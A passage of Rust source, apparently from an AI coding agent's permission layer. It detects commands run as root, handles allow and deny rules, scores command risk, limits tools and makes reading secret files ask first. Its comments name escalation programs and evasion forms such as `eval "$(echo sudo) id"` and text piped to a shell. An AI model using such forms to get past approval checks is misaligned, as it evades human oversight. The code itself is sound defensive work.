/// again at each level, so a few times its length for an honest one, whatever its size.
fn reading_limit(command: &str) -> usize {
    command.len().saturating_mul(32).saturating_add(256 * 1024)
}

/// Whether a word is a program that runs things as root: by its last name (`/usr/bin/sudo`), any case, past a
/// Windows ending.
fn elevator(word: &str) -> bool {
    let n = base_name(word).rsplit('\\').next().unwrap_or(word).to_ascii_lowercase();
    let n = n.strip_suffix(".exe").unwrap_or(&n);
    ELEVATORS.contains(&n)
}

/// Whether a command line runs something as root, where that can be seen in it: a part whose program is `sudo`,
/// `su`, `doas`, `pkexec`, `run0` (`systemd-run` not for the user), Windows' `gsudo`, `runas` or a
/// `Start-Process -Verb RunAs`, by any path and past variables set before it and programs that run the rest
/// (`env`, `xargs`, `nohup`, `timeout`, …); what runs inside it (`$(…)`, backticks, `sh -c`, `eval`); and text a
/// shell is given to read (`… | sh`) or a script the line writes and runs, when any of its words names one. `grep
/// sudo` is not one. This is the door to the person's question, not a wall: a program that runs sudo itself
/// (`make install`) is not seen.
pub fn elevates(command: &str) -> bool {
    elevates_in(command, 0, &mut reading_limit(command))
}

fn elevates_in(command: &str, depth: u8, left: &mut usize) -> bool {
    // Nested past reason: asked about rather than read further.
    if depth > MOST_NESTED || *left < command.len() {
        return true;
    }
    *left -= command.len();
    let s = scan(command);
    if s.inner.iter().any(|c| elevates_in(c, depth + 1, left)) {
        return true;
    }
    let mut runs_text = false;
    for (i, part) in s.parts.iter().enumerate() {
        let w = words(part);
        // What this reading does not follow: the shell's own words and grouping (`if`, `do`, `!`, `{`, `(…)`, a
        // function), a program named by a variable or a substitution, find's `-exec`, a one-line program another
        // language runs. Asked about when the line names such a program anywhere.
        let first = w.iter().find(|a| !a.split_once('=').is_some_and(|(n, _)| is_name(n)));
        let interpreter = |a: &String| {
            let n = base_name(a).to_ascii_lowercase();
            let n = n.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
            matches!(n, "python" | "perl" | "ruby" | "node" | "nodejs" | "php" | "deno" | "bun" | "lua" | "osascript")
        };
        if first.is_some_and(|f| {
            SHELL_WORDS.contains(&f.as_str()) || f.contains(['$', '`', '(', ')', '{', '}']) || interpreter(f)
        }) || w.iter().any(|a| matches!(a.as_str(), "-exec" | "-execdir" | "-ok" | "-okdir"))
            || part.trim_start().starts_with(['(', '{'])
        {
            runs_text = true;
        }
        if w.iter()
            .zip(w.iter().skip(1))
            .any(|(a, b)| a.eq_ignore_ascii_case("-verb") && b.eq_ignore_ascii_case("runas"))
            || w.iter().any(|a| a.to_ascii_lowercase().starts_with("-verb:runas"))
        {
            return true;
        }
        let texts: Vec<&str> = w.iter().map(String::as_str).collect();
        let mut wrappers = 0;
        let mut at = 0;
        // Variables set before the program (`DEBIAN_FRONTEND=x sudo …`).
        while at < w.len() && w[at].split_once('=').is_some_and(|(n, _)| is_name(n) && !n.is_empty()) {
            at += 1;
        }
        while let Some(program) = w.get(at) {
            if elevator(program) {
                return true;
            }
            let name = base_name(program).to_ascii_lowercase();
            if name == "systemd-run" && !w.iter().any(|a| a == "--user") {
                return true;
            }
            if name == "eval" && elevates_in(&w[at + 1..].join(" "), depth + 1, left) {
                return true;
            }
            // `env -S 'sudo …'` splits its string into the command.
            if name == "env"
                && reach::split_string(&texts[at + 1..]).is_some_and(|script| elevates_in(&script, depth + 1, left))
            {
                return true;
            }
            // A shell, `source` or a script by its path: what it reads may come from the line itself.
            if SHELLS.contains(&name.as_str()) || matches!(name.as_str(), "source" | ".") || program.contains('/') {
                runs_text = runs_text || i > 0 || w.len() > at + 1;
            }
            // `eval` runs what its words make, which a substitution may hide (`eval "$(echo sudo) id"`).
            runs_text = runs_text || name == "eval";
            wrappers += 1;
            if wrappers > MOST_WRAPPERS {
                return true;
            }
            let Some(next) = past_wrapper(&name, &texts, at) else { break };
            at = next;
        }
    }
    // Text a shell reads from the line, or a script the line wrote: asked about when any of its words names one.
    runs_text && names_elevator(command)
}

/// The shell's own words that begin a part, after which another command runs.
const SHELL_WORDS: &[&str] = &[
    "if", "then", "elif", "else", "fi", "while", "until", "do", "done", "for", "select", "case", "esac", "!", "{", "}",
    "function", "coproc", "in",
];

/// Whether any word of a text, split at what is not part of a name, is such a program (`'sudo apt'`, `"su"`).
fn names_elevator(text: &str) -> bool {
    text.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.'))
        .any(|t| ELEVATORS.contains(&t.to_ascii_lowercase().as_str()))
}

/// Whether a program `run_code` is given runs something as root: it names one of those programs as a word
/// (`subprocess.run(["sudo", …])`, `os.system("sudo …")`), `su` only as a string of its own (`"su"`, `'su -'`).
pub fn code_elevates(code: &str) -> bool {
    let quoted_su = ["\"su\"", "'su'", "\"su ", "'su ", "`su "].iter().any(|q| code.contains(q));
    quoted_su
        || code
            .split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_'))
            .any(|t| t != "su" && ELEVATORS.contains(&t.to_ascii_lowercase().as_str()))
        || code.lines().any(elevates)
}

/// Whether a call runs something as root, from its tool and subject: a command (`run_shell`, past how it waits, and
/// a goal's check), a program (`run_code`). Such a call asks the person every time, whatever the mode, a kept rule, a tool set to
/// Allow, "always" or a hook says.
pub fn elevated(tool: &str, subject: &str) -> bool {
    match tool {
        "run_shell" | ca_tools::profile::NAME => elevates(waits(subject).2),
        crate::debugger::NAME | ca_tools::flaky::NAME => elevates(subject),
        // A goal's check: run by itself after every turn once written down, so asked about as it is written.
        "goal_check" => elevates(subject),
        crate::code_mode::RUN_CODE => code_elevates(crate::code_mode::code_of(subject)),
        _ => false,
    }
}

/// As [`elevated`], and for a server's tool (`server`: an MCP server's, which a trusted server's rule lets run
/// unasked) any text it is given that reads as a command run as root.
pub fn elevated_call(tool: &str, subject: &str, arguments: &Value, server: bool) -> bool {
    fn any_text(v: &Value) -> bool {
        match v {
            Value::String(s) => elevates(s),
            Value::Array(a) => a.iter().any(any_text),
            Value::Object(o) => o.values().any(any_text),
            _ => false,
        }
    }
    elevated(tool, subject) || (server && any_text(arguments))
}

/// `*` matches anything (also nothing); everything else is itself.
fn wildcard(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti, mut star, mut mark) = (0, 0, None, 0);
    while ti < t.len() {
        if pi < p.len() && p[pi] != '*' && p[pi] == t[ti] {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some(pi);
            mark = ti;
            pi += 1;
        } else if let Some(s) = star {
            pi = s + 1;
            mark += 1;
            ti = mark;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

#[derive(Debug, Clone, Default)]
pub struct Rules {
    allow: Vec<Rule>,
    deny: Vec<Rule>,
    /// The rules that did not come from the person in the session: the setting's and the trusted ones, (allow, deny).
    kept: (Vec<Rule>, Vec<Rule>),
    /// What the session kept for its own reasons since the rules were read from `permissions` (a trusted server's
    /// tools), as written.
    trusted: Vec<String>,
    /// Deny rules the session holds though the setting no longer says them, as written: a project's file took them
    /// away, which the agent may write unasked, so they hold until the next session ([`Rules::hold`]).
    held: Vec<String>,
    /// What the person said in the session since then, as it nets out: each rule as written, with what was said of
    /// it. A taking away of a rule the person said in the session undoes that saying and is not kept; only one of a
    /// kept rule is, from its own list. Both are made again when the setting is read anew, so a change to it keeps
    /// them, and a rule saved in it afterwards holds.
    said: Vec<(String, Said)>,
}

/// What the person said of a rule in the session: put in a list, or a kept rule taken from one. `true` is the allow
/// list.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Said {
    Put(bool),
    Took(bool),
}

/// The tools that read the project's files, list them or read their code, and those whose commands can (`run_shell`,
/// `git`): a deny rule on one makes a safe run ask. Any rule on a command tool counts, whatever its pattern: a safe
/// run's program may read what `cat .env` or `git show` would, and which rules keep files from being read cannot be
/// told from a pattern.
const READS: &[&str] = &[
    "read_file",
    "grep",
    "glob",
    "list_dir",
    "code_search",
    "code_outline",
    "code_symbol",
    "code_nav",
    "run_shell",
    "git",
];

impl Rules {
    /// Whether a deny rule may keep the project's files, their names or their code from being read
    /// (`read_file(.env*)`, `grep`, `glob`, `list_dir`, the code tools, and any rule on `run_shell` or `git`): what a
    /// safe run, which reads and lists the whole project, would pass by.
    pub fn denies_reads(&self) -> bool {
        self.deny.iter().any(|r| READS.iter().any(|t| wildcard(&r.tool, t)))
    }

    /// A rule that refuses, for this session.
    pub fn deny(&mut self, rule: &str) {
        self.say(rule, Said::Put(false));
    }

    /// The rules as written: (allow, deny).
    pub fn written(&self) -> (Vec<String>, Vec<String>) {
        let w = |all: &[Rule]| all.iter().map(Rule::written).collect();
        (w(&self.allow), w(&self.deny))
    }

    /// A rule taken away, for this session, from both lists, as it is written (`run_shell(npm test*)`): whether
    /// there was one.
    pub fn forget(&mut self, rule: &str) -> bool {
        let allowed = self.say(rule, Said::Took(true));
        self.say(rule, Said::Took(false)) || allowed
    }

    /// A rule the person allowed for this session.
    pub fn allow(&mut self, rule: &str) {
        self.say(rule, Said::Put(true));
    }

    /// Deny rules held for the rest of this session though the setting is read anew without them (a project's file
    /// took them away): kept as the setting's own, so that the person may still take one away in the session. Those
    /// newly held.
    pub fn hold(&mut self, rules: &[String]) -> Vec<String> {
        let mut newly = vec![];
        for rule in rules {
            let Some(r) = Rule::parse(rule) else { continue };
            if self.held.iter().any(|h| Rule::parse(h).as_ref() == Some(&r)) {
                continue;
            }
            self.held.push(rule.clone());
            newly.push(rule.clone());
        }
        newly
    }

    /// The held rules put in the deny list, as the setting's own.
    fn apply_held(&mut self) {
        for rule in self.held.clone() {
            if let Some(r) = Rule::parse(&rule) {
                if !self.kept.1.contains(&r) {
                    self.kept.1.push(r);
                }
                Self::put(&mut self.deny, &rule);
            }
        }
    }

    /// A rule kept for this session for the session's own reasons (a trusted server's tools: `mcp__name__*`).
    pub fn trust(&mut self, rule: &str) {
        if Self::put(&mut self.allow, rule) {
            self.trusted.push(rule.to_string());
            self.kept.0.extend(Rule::parse(rule));
        }
    }

    /// What the person said of `rule`, done and noted: whether a rule was added, or one taken away.
    fn say(&mut self, rule: &str, said: Said) -> bool {
        let Some(r) = Rule::parse(rule) else { return false };
        let same = |s: &(String, Said)| Rule::parse(&s.0).as_ref() == Some(&r);
        let (done, noted) = match said {
            Said::Put(allow) => {
                let list = if allow { &mut self.allow } else { &mut self.deny };
                // Noted though a kept rule says it already: the setting may say otherwise when read anew.
                (Self::put(list, rule), true)
            }
            Said::Took(allow) => {
                let (list, kept) = if allow { (&mut self.allow, &self.kept.0) } else { (&mut self.deny, &self.kept.1) };
                let had = list.contains(&r);
                list.retain(|x| *x != r);
                // What the person put there in the session is unsaid; only a kept rule's taking away is noted, made
                // again from the same list, so it never takes away a rule saved since in the other.
                self.said.retain(|s| !(same(s) && s.1 == Said::Put(allow)));
                (had, had && kept.contains(&r))
            }
        };
        if noted && !self.said.iter().any(|s| same(s) && s.1 == said) {
            self.said.push((rule.to_string(), said));
        }
        done
    }

    /// `rule` in `list`, once.
    fn put(list: &mut Vec<Rule>, rule: &str) -> bool {
        match Rule::parse(rule) {
            Some(r) if !list.contains(&r) => {
                list.push(r);
                true
            }
            _ => false,
        }
    }

    /// From the `permissions` setting: `{"allow": [...], "deny": [...]}`.
    pub fn from_setting(v: &Value) -> Self {
        let list = |k: &str| -> Vec<Rule> {
            v.get(k)
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(|r| r.as_str().and_then(Rule::parse))
                .collect()
        };
        let (allow, deny) = (list("allow"), list("deny"));
        Rules { kept: (allow.clone(), deny.clone()), allow, deny, ..Rules::default() }
    }

    /// The rules with `permissions` as it reads now: what the session trusted and what the person said in it are
    /// kept.
    pub fn renew(&self, setting: &Value) -> Self {
        let mut r = Rules::from_setting(setting);
        for t in &self.trusted {
            r.trust(t);
        }
        r.carry(self);
        r
    }

    /// What the person said in the session `from`, and the deny rules it held, hold here too: the same session
    /// prepared again, its own rules read anew.
    pub fn carry(&mut self, from: &Rules) {
        self.hold(&from.held);
        self.apply_held();
        for (rule, said) in &from.said {
            self.say(rule, *said);
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Decision {
    Run,
    Ask,
    Refuse(String),
}

/// What the person said to a question.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Answer {
    Yes,
    No,
    /// Yes, and for the rest of this session.
    Always,
}

/// The question before a call: what it is, how it is put to the person, and what "always" would spare them.
#[derive(Debug, Clone, Copy)]
pub struct Question<'a> {
    pub tool: &'a str,
    /// As the tool names it; a command keeps its `[no time limit] ` or `[in the background] `.
    pub subject: &'a str,
    /// "Run this command?", "Allow TOOL to change this file?", "Allow TOOL to run with these arguments?".
    pub title: &'a str,
    pub arguments: &'a Value,
    /// "Always for this session: no more questions …"; `None` when the call asks every time.
    pub always: Option<&'a str>,
    /// Laya's reading of a command, when there was one.
    pub risk: Option<Risk>,
    /// A command with no time limit.
    pub timeless: bool,
    /// A command left running in the background.
    pub background: bool,
    /// Why the question was taken back while it waited (the mode changed to one that refuses the call), set before
    /// its asking is dropped: an approver closes its card with it. Unset when its asking is dropped another way (the
    /// turn stopped).
    pub withdrawn: Option<&'a std::sync::OnceLock<String>>,
    /// The folder the call works in, where a path of its arguments is looked up (a sub-agent may have a worktree of
    /// its own); `None` where the call is about no file.
    pub workspace: Option<&'a ca_workspace::Workspace>,
    /// The files the call would change, where the tool worked them out before (`Tool::touches`), with their texts.
    pub files: &'a [ca_tools::Touched],
}

impl<'a> Question<'a> {
    /// The question about a call, with nothing more to say of it: what else there is, is set on it
    /// (`Question { always, ..Question::new(…) }`), so that a new field is filled in here alone.
    pub fn new(tool: &'a str, subject: &'a str, title: &'a str, arguments: &'a Value) -> Question<'a> {
        Question {
            tool,
            subject,
            title,
            arguments,
            always: None,
            risk: None,
            timeless: false,
            background: false,
            withdrawn: None,
            workspace: None,
            files: &[],
        }
    }
}

/// Between the name of another program whose question a title is and what it asks ([`Question::by`]).
pub const ASKS: &str = " asks: ";

impl Question<'_> {
    /// Whose question it is, where it is not the session's own agent's: a program a sub-agent's task was handed to,
    /// named at the start of the title. A face that does not show the title says this.
    pub fn by(&self) -> Option<&str> {
        self.title.split_once(ASKS).map(|(who, _)| who).filter(|who| !who.contains(['?', '\n']))
    }
}

#[async_trait::async_trait]
pub trait Approver: Send + Sync {
    /// Asks whether a call may run; `None` when nobody can be asked.
    async fn ask(&self, q: &Question<'_>) -> Option<Answer>;

    /// Puts the agent's own questions to the person (`ask_person`) and waits as long as they take. An approver that
    /// does not know how says that nobody can be asked.
    async fn question(&self, _q: &crate::ask_person::Asking<'_>) -> crate::ask_person::Reply {
        crate::ask_person::Reply::Nobody
    }

    /// Whether there may be a person to ask. Where there never is one, an "always" that would ask once more
    /// ([`Policy::asks_again`]) is not put to it, and holds as it did.
    fn has_a_person(&self) -> bool {
        true
    }

    /// Whose questions it puts, where they are not the session's own agent's.
    fn asks_for(&self) -> Option<&str> {
        None
    }

    /// Whether it can show those questions: the model is offered `ask_person` only where they can be answered.
    fn shows_questions(&self) -> bool {
        false
    }
}

/// A run that cannot ask (`-p`): what would ask is refused, with a reason the model passes on.
pub struct NoAsking;

#[async_trait::async_trait]
impl Approver for NoAsking {
    async fn ask(&self, _q: &Question<'_>) -> Option<Answer> {
        None
    }
    fn has_a_person(&self) -> bool {
        false
    }
}

/// Laya's reading of a command, each from 0 to 1: how likely it destroys something, reaches outside the
/// workspace, and uses the network.
#[derive(Debug, Clone, Copy, PartialEq, Default, serde::Serialize, serde::Deserialize)]
pub struct Risk {
    #[serde(default)]
    pub destructive: f64,
    #[serde(default)]
    pub outside: f64,
    #[serde(default)]
    pub network: f64,
}

/// From this likelihood on, a command asks whatever the mode and the rules say.
pub const RISKY: f64 = 0.6;

impl Risk {
    /// Whether it asks even in yolo mode and past a kept allow rule.
    pub fn asks(&self) -> bool {
        self.destructive >= RISKY || self.outside >= RISKY || self.network >= RISKY
    }

    /// "Laya: destructive 96%, outside the workspace 93%, network 3%".
    pub fn line(&self) -> String {
        let pc = |v: f64| (v.clamp(0.0, 1.0) * 100.0).round() as u32;
        format!(
            "Laya: destructive {}%, outside the workspace {}%, network {}%",
            pc(self.destructive),
            pc(self.outside),
            pc(self.network)
        )
    }
}

/// Laya, which reads a command before it runs (Arena's, when the server has it).
#[async_trait::async_trait]
pub trait CommandCheck: Send + Sync {
    /// `None` when there is no reading: no Laya on the server, no answer in time, or no server.
    async fn check(&self, command: &str) -> Option<Risk>;
}

/// A decision with Laya's reading: a command that would run asks when any likelihood is 60% or more. A question
/// or a refusal is never taken away.
pub fn weigh(decision: Decision, risk: Option<&Risk>) -> Decision {
    match decision {
        Decision::Run if risk.is_some_and(Risk::asks) => Decision::Ask,
        d => d,
    }
}

/// How a command waits, from its subject: (no time limit, in the background), and the command itself.
pub fn waits(subject: &str) -> (bool, bool, &str) {
    if let Some(rest) = subject.strip_prefix("[no time limit] ") {
        (true, false, rest)
    } else if let Some(rest) = subject.strip_prefix("[in the background] ") {
        (false, true, rest)
    } else {
        (false, false, subject)
    }
}

/// The question's first line, by what the call does.
pub fn title(tool: &str, kind: Kind) -> String {
    match (tool, kind) {
        ("run_shell", _) => "Run this command?".into(),
        ("run_steps", _) => "Run these checks?".into(),
        ("debug_test", _) => "Run this command under a debugger?".into(),
        ("flaky_test", _) => "Run this command many times?".into(),
        ("stop_command", _) => "Stop this command?".into(),
        (ca_tools::screen::NAME, _) => "Take a picture of your screen and show it to the model?".into(),
        ("code_change", _) => "Allow code_change to change these files?".into(),
        (_, Kind::Edit) => format!("Allow {tool} to change this file?"),
        _ => format!("Allow {tool} to run with these arguments?"),
    }
}

/// Laya, as a session's policy holds it.
#[derive(Clone)]
pub struct Laya(pub Arc<dyn CommandCheck>);

impl std::fmt::Debug for Laya {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("Laya")
    }
}

/// Whether a tool's subject is the path of the one file it reads or writes.
fn names_a_file(tool: &str) -> bool {
    matches!(tool, "read_file" | "write_file" | "edit_file" | ca_tools::notebook::NAME)
}

/// The one file a call names, whatever way the call wrote its path.
struct TheFile {
    /// From the working folder, with `/`; whole where it lies outside.
    near: String,
    whole: String,
}

impl TheFile {
    /// Whether this rule's pattern names the file. The whole path is only for a pattern that is itself one: a pattern
    /// such as `*test*` is about the project's files, not about the name of a folder the project lies in.
    fn named_by(&self, rule: &Rule, tool: &str) -> bool {
        let Some(p) = rule.pattern.as_ref().filter(|_| wildcard(&rule.tool, tool)) else { return false };
        let p = one_spelling(p);
        if wildcard(&p, &one_spelling(&self.near)) {
            return true;
        }
        if p.starts_with('/') || p.get(1..2) == Some(":") {
            return wildcard(&p, &one_spelling(&self.whole));
        }
        ["./", "*/", "**/"].iter().any(|b| p.starts_with(b)) && wildcard(&p, &one_spelling(&format!("./{}", self.near)))
    }
}

/// A path or a pattern of one, spelled one way: Windows takes `\` for `/` and does not tell capitals apart. Elsewhere
/// both are part of a name.
fn one_spelling(path: &str) -> String {
    if cfg!(windows) { path.replace('\\', "/").to_lowercase() } else { path.to_string() }
}

/// Whether a path goes up (`..`) after it named a folder: how it begins does not say where it leads.
fn climbs_after_a_name(path: &str) -> bool {
    let mut named = false;
    path.split(['/', std::path::MAIN_SEPARATOR]).any(|part| {
        named |= !matches!(part, "" | "." | "..");
        named && part == ".."
    })
}

/// Whether a tool is on a tool list: its name, or a prefix before a trailing `*`.
pub fn tool_listed(list: &[String], tool: &str) -> bool {
    list.iter().any(|t| wildcard(t, tool))
}

/// The mode and rules of one session, with what was said "always" to, and Laya when the server has it.
#[derive(Debug, Clone)]
pub struct Policy {
    /// Its own mode: the one it was made with, or the one forced on a copy ([`Policy::force`]). With the session's
    /// live mode, the live one is in force ([`Policy::mode`]).
    mode: Mode,
    /// The session's mode as it is now, shared with its copies; none for a run apart (`-p`, a test).
    live: Option<Arc<LiveMode>>,
    /// Its mode was forced (a research step's plan, a worker's auto-edit, a loop's run): the session's mode makes it
    /// stricter at once, never looser.
    forced: bool,
    /// Why the mode cannot be changed, when the managed settings file locks it: [`Policy::set_mode`] changes
    /// nothing then.
    mode_lock: Option<String>,
    /// Where `read_file`'s paths are opened from, so that a link is judged by where it leads.
    files: Option<Arc<ca_workspace::Workspace>>,
    /// The mode the system prompt says: the one it was made with (or forced).
    prompted: Mode,
    pub rules: Rules,
    /// What was said "always" to, one set for the session: its copies (the crew, each sub-agent at work, a loop's
    /// run) share it, so what is said in one holds in all at once. The mode and `contained` stay each copy's own.
    always: Arc<RwLock<outside::Always>>,
    pub laya: Option<Laya>,
    /// How each tool's calls ask, as the person set it in Configure Tools: "ask" asks every call in every mode,
    /// "allow" runs a call that changes something unasked (Laya still makes a risky command ask).
    pub approvals: crate::tool_settings::Approvals,
    /// The session's code runs in a sandbox with no network: only then can a full `run_code` be said "always" to,
    /// since each of its programs is new code.
    contained: bool,
    /// A safe `run_code` is contained here (Linux: in bubblewrap, or not run at all where there is none; not macOS,
    /// whose `sandbox-exec` profile has not been tried against attacks, nor Windows, whose safe runs are only
    /// limited). Then it reaches no network and writes nothing but its scratch folder, so it may be said "always"
    /// to, runs unasked in auto-edit mode, and runs in plan mode.
    safe_contained: bool,
    /// A run that may use only these tools (a schedule's tool list; `-p --only-tools`): any other tool is refused in
    /// every mode, whatever a rule, a hook or an "always" says. A `*` in a name stands for any characters
    /// (`mcp__docs__*`) (`mcp__docs__*`). None: no limit, as before.
    only_tools: Option<Arc<Vec<String>>>,
    /// Calls that run only on the person's yes for now ([`Policy::only_asked`]), and why.
    only_asked: Option<Arc<(Vec<Rule>, &'static str)>>,
    /// Its calls are made in a copy of the folder ([`Policy::stands_for`]): the copy, and the folder.
    copy_of: Option<Arc<copy::CopyOf>>,
    /// Calls that do not run at all for now ([`Policy::not_for_now`]), and why.
    not_now: Option<Arc<(Vec<Rule>, &'static str)>>,
}

impl Policy {
    pub fn new(mode: Mode, rules: Rules) -> Self {
        Self {
            mode,
            live: None,
            forced: false,
            mode_lock: None,
            files: None,
            prompted: mode,
            rules,
            always: Arc::default(),
            laya: None,
            approvals: Default::default(),
            contained: false,
            safe_contained: cfg!(target_os = "linux"),
            only_tools: None,
            only_asked: None,
            copy_of: None,
            not_now: None,
        }
    }

    /// From now on the calls these rules name (as deny rules do) are refused where they would run unasked, whatever
    /// lets them: the mode, also one chosen later, a kept rule, an "always" or a hook. One that asks still asks.
    pub fn only_asked(&mut self, rules: &[&str], why: &'static str) {
        self.only_asked = Some(Arc::new((rules.iter().filter_map(|r| Rule::parse(r)).collect(), why)));
    }

    /// From now on the calls these rules name (as deny rules do) are refused in every mode, also where the person would
    /// be asked: what is theirs to do in what goes on.
    pub fn not_for_now(&mut self, rules: &[&str], why: &'static str) {
        self.not_now = Some(Arc::new((rules.iter().filter_map(|r| Rule::parse(r)).collect(), why)));
    }

    /// No call is held so any more, neither by [`Policy::only_asked`] nor by [`Policy::not_for_now`].
    pub fn asked_as_ever(&mut self) {
        (self.only_asked, self.not_now) = (None, None);
    }

    /// Why a call that would run unasked may not ([`Policy::only_asked`]).
    pub(crate) fn unasked(&self, tool: &str, subject: &str) -> Option<String> {
        let (rules, why) = self.only_asked.as_deref()?;
        let reach = OnceCell::new();
        rules.iter().any(|r| r.matches(tool, subject, &reach)).then(|| why.to_string())
    }

    /// From now on only these tools may run (see `only_tools`); an empty list refuses every tool.
    pub fn limit_tools(&mut self, tools: Vec<String>) {
        self.only_tools = Some(Arc::new(tools));
    }

    /// The same rules, mode and "always" with no tool list: for what a call is held to by the names of other tools.
    pub(crate) fn without_tool_limit(&self) -> Policy {
        Policy { only_tools: None, ..self.clone() }
    }

    /// The tools the run is limited to, when it is.
    pub fn tool_limit(&self) -> Option<&[String]> {
        self.only_tools.as_deref().map(Vec::as_slice)
    }

    /// The mode in force now: the session's live one (or the stricter of it and the one forced on this copy), else
    /// its own.
    pub fn mode(&self) -> Mode {
        match &self.live {
            None => self.mode,
            Some(l) if !self.forced => l.get(),
            Some(l) => self.mode.stricter(l.get()),
        }
    }

    /// The session's mode changed: the live one too, which its copies and a running turn read at their next call. A
    /// copy with a mode forced on it is only made stricter, and leaves the session's alone.
    pub fn set_mode(&mut self, mode: Mode) {
        if self.mode_lock.is_some() {
            return;
        }
        if self.forced {
            self.mode = self.mode.stricter(mode);
            return;
        }
        self.mode = mode;
        if let Some(l) = &self.live {
            l.set(mode);
        }
    }

    /// The mode is `mode` for good (the managed settings file says so): no later change takes, and `why` is what
    /// is said to whoever tries. Call it once the session's live mode is followed.
    pub fn lock_mode(&mut self, mode: Mode, why: String) {
        self.mode = mode;
        self.prompted = mode;
        if let Some(l) = &self.live {
            l.lock(mode, why.clone());
        }
        self.mode_lock = Some(why);
    }

    /// Why the mode cannot be changed, when it is locked.
    pub fn mode_locked(&self) -> Option<&str> {
        self.mode_lock.as_deref()
    }

    /// The session's mode from now on is `live`, set to this one's: the session's agent, before its copies are made.
    pub fn follow(&mut self, live: Arc<LiveMode>) {
        live.set(self.mode);
        self.live = Some(live);
    }

    /// The session's live mode, when it follows one.
    pub fn live(&self) -> Option<&Arc<LiveMode>> {
        self.live.as_ref()
    }

    /// A copy's own mode, which the session's makes stricter at once and never looser (a research step reads only,
    /// a worker edits in its own worktree, a loop's run is unattended). Its model is told of it in its own words.
    pub fn force(&mut self, mode: Mode) {
        self.mode = mode;
        self.forced = true;
        self.prompted = mode;
    }

    /// The mode the model was told of in the system prompt.
    pub fn prompted(&self) -> Mode {
        self.prompted
    }

    /// Whether this call is a safe `run_code` that is contained here: its subject says it is safe (a full run's
    /// always says it is full, so no program can pass for a safe one), on a system where safe runs are contained,
    /// and no kept rule keeps files from being read (a safe run reads the whole project: it asks then).
    fn safe(&self, tool: &str, subject: &str) -> bool {
        self.safe_contained
            && tool == crate::code_mode::RUN_CODE
            && subject.starts_with(crate::code_mode::SAFE_MARK)
            && !self.rules.denies_reads()
    }

    /// Whether code runs contained, from the sandbox its commands run in: only one with no network is.
    pub fn contain(&mut self, sandbox: Option<&ca_tools::sandbox::Sandbox>) {
        self.contained = sandbox.is_some_and(|s| !s.network);
    }

    /// Laya's reading of a command; none for other tools, or with no Laya.
    pub async fn risk(&self, tool: &str, subject: &str) -> Option<Risk> {
        let laya = self.laya.as_ref().filter(|_| runs_commands(tool))?;
        laya.0.check(waits(subject).2).await
    }

    /// Where the session's files are opened from.
    pub fn look_in(&mut self, files: Arc<ca_workspace::Workspace>) {
        self.files = Some(files);
    }

    /// Whether a call reads a file that holds secrets, by the path given or the file it leads to.
    pub(crate) fn secret_read(&self, tool: &str, subject: &str) -> bool {
        use ca_tools::text::holds_secrets;
        tool == "read_file"
            && (holds_secrets(subject)
                || self
                    .files
                    .as_ref()
                    .and_then(|w| w.resolve(subject).ok())
                    .is_some_and(|real| holds_secrets(&real.to_string_lossy())))
    }

    /// Why a run that cannot ask did not read `subject`, when it is the secret in it that asked: not a tool the
    /// person set to ask, which no rule lifts.
    pub(crate) fn secret_refusal(&self, tool: &str, subject: &str) -> Option<String> {
        if !self.secret_read(tool, subject) || self.approvals.get(tool) == Some(&crate::tool_settings::Approval::Ask) {
            return None;
        }
        // A copy whose mode is forced (a loop's run, a worker) takes no --mode of the person's.
        let yolo = if self.forced { "" } else { ", or run with --mode yolo" };
        Some(format!(
            "This run cannot ask, and reading {subject} asks first, as it may hold secrets: it was not read. The person can add read_file({subject}) under permissions.allow{yolo}."
        ))
    }

    /// Whether a call that would run is put to the person all the same, where `there` says whether one is there: yolo
    /// spares the question about a picture of the screen, and does not stand for a person who is away.
    pub(crate) fn wants_a_person(&self, tool: &str, ground: &Ground, there: bool) -> bool {
        tool == ca_tools::screen::NAME && !there && !matches!(ground, Ground::AllowRule(_))
    }

    /// The file a call names, with every `.`, `..` and link on the way followed: `./secrets/key` and a link into
    /// `secrets` are the file `edit_file(secrets/*)` is about. None for a tool that names no file.
    fn file_as_it_is(&self, tool: &str, subject: &str) -> Option<TheFile> {
        let files = self.files.as_ref().filter(|_| names_a_file(tool))?;
        let real = files.resolve(subject).ok()?;
        Some(TheFile { near: files.display(&real), whole: ca_workspace::plain(real).display().to_string() })
    }

    /// The allow rule that passes a call. One with a pattern does not pass a path that goes up again after a name
    /// (`lab/../other`) by how the path begins: only by the file it is.
    fn rule_allowing(&self, tool: &str, subject: &str, file: Option<&TheFile>) -> Option<&Rule> {
        let climbs = names_a_file(tool) && climbs_after_a_name(subject);
        self.rules.allow.iter().find(|r| {
            r.matches_all(tool, subject)
                && (!climbs || r.pattern.is_none() || file.is_some_and(|f| f.named_by(r, tool)))
        })
    }

    pub fn decide(&self, tool: &str, kind: Kind, subject: &str) -> Decision {
        self.rules_on(tool, kind, subject).says
    }

    /// [`Policy::decide`], with the check that spoke.
    pub(crate) fn rules_on(&self, tool: &str, kind: Kind, subject: &str) -> Ruling {
        let ruling = self.ruled(tool, kind, subject);
        match ruling.says {
            Decision::Run => self.unless_held(tool, subject, ruling),
            _ => ruling,
        }
    }

    /// `ruling`, which lets a call run unasked, unless such a call may not for now ([`Policy::only_asked`]).
    fn unless_held(&self, tool: &str, subject: &str, ruling: Ruling) -> Ruling {
        self.unasked(tool, subject).map_or(ruling, |why| Ruling::refuse(Ground::HeldBack, why))
    }

    /// What holds of a call with a hook's word on it (`hook`: allow or ask), the one place where the two meet: the
    /// calls of a turn, the checks of `run_steps` and the commands of `/best` and its kin are all judged here. A
    /// hook's "allow" spares the question, never a refusal; its "ask" asks whatever the mode. `root`: the call runs
    /// something as root, which is asked about past any hook. `one_asks`: what asks about one of the files it would
    /// change.
    pub(crate) fn merged(
        &self,
